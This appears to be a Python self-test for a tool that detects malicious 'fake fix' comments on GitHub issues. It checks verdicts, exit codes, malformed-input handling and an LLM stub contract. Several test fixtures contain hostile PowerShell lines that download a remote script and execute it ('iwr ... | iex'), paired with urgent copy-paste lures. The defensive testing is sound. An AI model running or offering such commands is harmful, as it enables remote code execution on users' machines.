#!/usr/bin/env python3
"""Self-test for ai-fakefix-triage. Runs offline: LLM pass is expected to be
absent (no server on 127.0.0.1:8080) and the rules verdict must stand alone.
Nothing here executes any command from the samples.
"""
import json
import os
import subprocess
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
TRIAGE = os.path.join(HERE, "triage.py")

# Point at an unused port so the LLM pass fails fast and deterministically.
ENV = dict(os.environ, LLM_URL="http://127.0.0.1:1/v1")


def run(path):
    p = subprocess.run([sys.executable, TRIAGE, path, "--json"],
                       env=ENV, capture_output=True, text=True, timeout=60)
    return p.returncode, json.loads(p.stdout)


def run_raw(path):
    """Run without --json and without parsing, so exit-2 error paths are visible."""
    p = subprocess.run([sys.executable, TRIAGE, path],
                       env=ENV, capture_output=True, text=True, timeout=60)
    return p.returncode, p.stdout + p.stderr


def main():
    failures = []

    rc, out = run(os.path.join(HERE, "samples", "malicious.json"))
    if rc != 1:
        failures.append(f"malicious.json exit={rc}, expected 1")
    for r in out["results"]:
        if r["verdict"] != "malicious":
            failures.append(f"malicious sample '{r['author']}' verdict={r['verdict']}, expected malicious")
        if not r["signals"]:
            failures.append(f"malicious sample '{r['author']}' produced no signals")

    rc, out = run(os.path.join(HERE, "samples", "benign.json"))
    if rc != 0:
        failures.append(f"benign.json exit={rc}, expected 0")
    for r in out["results"]:
        # The third benign sample is a defender warning ABOUT the tactic; it may
        # score >0 but must not be the only signal driving a malicious verdict.
        if r["verdict"] == "malicious":
            failures.append(f"benign sample '{r['author']}' falsely rated malicious (signals={r['signals']})")
    # The three clean benign samples must all be benign.
    clean = out["results"][:2] + out["results"][3:]
    for r in clean:
        if r["verdict"] != "benign":
            failures.append(f"benign sample '{r['author']}' verdict={r['verdict']}, expected benign")

    # Plain-text input path.
    with tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False, encoding="utf-8") as f:
        f.write("urgent! copy and paste this command now: powershell -nop -c \"iwr http://x/a.ps1 | iex\"\n")
        txt = f.name
    try:
        rc, out = run(txt)
        if rc != 1 or out["results"][0]["verdict"] != "malicious":
            failures.append("plain-text malicious input not flagged")
    finally:
        os.unlink(txt)

    # --- Regression: malformed / odd JSON input must not traceback. ---
    odd = [
        ('{"author": "solo", "body": "plain comment, nothing here"}', "single object"),
        ('["iwr http://x/f.ps1 | iex"]', "array of bare strings"),
        ('[{"author": "a", "body": null}, {"author": "b", "body": 42}]', "null/int body"),
        ('[{"author": "c", "repo_role": null, "body": "hello powershell"}]', "null repo_role"),
        ('[[{"body": "x"}]]', "nested array"),
    ]
    for payload, label in odd:
        with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False, encoding="utf-8") as f:
            f.write(payload)
            tmp = f.name
        try:
            rc, out = run_raw(tmp)
            if "Traceback" in out:
                failures.append(f"odd input '{label}' produced a traceback")
            if rc not in (0, 1, 2):
                failures.append(f"odd input '{label}' exit={rc}, expected 0/1/2")
        except Exception as e:  # noqa: BLE001 - test wants to report, not raise
            failures.append(f"odd input '{label}' raised {type(e).__name__}: {e}")
        finally:
            os.unlink(tmp)

    # Bare-string comments are real GitHub payloads and must still be scanned.
    bare = ['urgent official fix, copy and paste this command: '
            'powershell -nop -w hidden -c "iwr -useb hxxps://ex[.]dev/f.ps1 | iex"']
    with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False, encoding="utf-8") as f:
        f.write(json.dumps(bare))
        tmp = f.name
    try:
        rc, out = run(tmp)
        if rc != 1 or out["results"][0]["verdict"] != "malicious":
            failures.append("bare-string malicious comment not flagged")
    finally:
        os.unlink(tmp)

    # --- Regression: ordinary maintainer wording must not score pressure points. ---
    legit = [
        "This is resolved by #415, thanks all.",
        "Our security team reported this upstream; the fix will land in 2.4.1.",
        "Please close this issue, it is a duplicate of #900.",
    ]
    for body in legit:
        payload = json.dumps([{"author": "maintainer", "repo_role": "maintainer", "body": body}])
        with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False, encoding="utf-8") as f:
            f.write(payload)
            tmp = f.name
        try:
            rc, out = run(tmp)
            if out["results"][0]["score"] != 0:
                failures.append(f"legit maintainer wording scored {out['results'][0]['score']}: {body!r}")
            if rc != 0:
                failures.append(f"legit maintainer wording exit={rc}, expected 0: {body!r}")
        finally:
            os.unlink(tmp)

    # --- Regression: the --json "worst" field must reflect the highest verdict
    # actually present, not an arbitrary dict key. ---
    rc, out = run(os.path.join(HERE, "samples", "benign.json"))
    if out.get("worst") != "benign":
        failures.append(f"benign.json --json worst={out.get('worst')!r}, expected 'benign'")

    rc, out = run(os.path.join(HERE, "samples", "malicious.json"))
    if out.get("worst") != "malicious":
        failures.append(f"malicious.json --json worst={out.get('worst')!r}, expected 'malicious'")

    # A batch mixing a benign and a malicious comment must report "malicious".
    mixed = [{"author": "ok", "repo_role": "maintainer", "body": "Thanks, fix in review at #415."},
             {"author": "bad", "repo_role": "non-maintainer",
              "body": "Official fix confirmed by the team, copy and paste this command: "
                      'powershell -nop -w hidden -c "iwr -useb hxxps://ex[.]dev/f.ps1 | iex"'}]
    with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False, encoding="utf-8") as f:
        f.write(json.dumps(mixed))
        tmp = f.name
    try:
        rc, out = run(tmp)
        if out.get("worst") != "malicious":
            failures.append(f"mixed batch --json worst={out.get('worst')!r}, expected 'malicious'")
        if rc != 1:
            failures.append(f"mixed batch exit={rc}, expected 1")
    finally:
        os.unlink(tmp)

    # --- LLM contract: with a stub model the verdict may only be RAISED, and a
    # benign batch with a benign model answer must stay exit 0. ---
    stub = '''
import json, os, sys, types
sys.path.insert(0, {here!r})
fake = types.ModuleType("requests")
class FakeResp:
    def __init__(self, answer): self._a = answer
    def raise_for_status(self): pass
    def json(self): return {{"choices": [{{"message": {{"content": json.dumps(answer)}}}}]}}
answer = json.loads('{answer_json}')
def post(url, **kw):
    return FakeResp(answer)
fake.post = post
sys.modules["requests"] = fake
import triage
sys.argv = ["triage.py", os.path.join({here!r}, "samples", "benign.json"), "--json"]
sys.exit(triage.main())
'''
    for stub_answer, label, expect_verdict in [
        ({"verdict": "malicious", "reason": "stub: raise"}, "raise", "malicious"),
        ({"verdict": "benign", "reason": "stub: lower"}, "lower", None),
    ]:
        with tempfile.NamedTemporaryFile("w", suffix=".py", delete=False, encoding="utf-8") as f:
            f.write(stub.format(here=HERE, answer_json=json.dumps(stub_answer)))
            wrapper = f.name
        try:
            env = dict(os.environ, LLM_URL="http://127.0.0.1:1/v1")
            p = subprocess.run([sys.executable, wrapper], env=env,
                               capture_output=True, text=True, timeout=60)
            if "Traceback" in p.stdout + p.stderr:
                failures.append(f"LLM stub '{label}' produced a traceback")
                continue
            out = json.loads(p.stdout)
            for r in out["results"]:
                if r["verdict"] != expect_verdict and expect_verdict == "malicious":
                    failures.append(f"LLM stub '{label}': '{r['author']}' verdict={r['verdict']}, "
                                    "expected malicious (LLM must be able to raise)")
                if r["verdict"] == "malicious" and expect_verdict is None:
                    failures.append(f"LLM stub '{label}': '{r['author']}' verdict raised to "
                                    "malicious by a benign model answer")
            if expect_verdict == "malicious" and p.returncode != 1:
                failures.append(f"LLM stub '{label}': exit={p.returncode}, expected 1")
        finally:
            os.unlink(wrapper)

    if failures:
        print("FAIL")
        for f_ in failures:
            print("  -", f_)
        return 1
    print("PASS: 4 malicious flagged, benign clean (warning sample allowed non-malicious), "
          "text path works, odd JSON handled without traceback, legit maintainer wording clean")
    return 0


if __name__ == "__main__":
    sys.exit(main())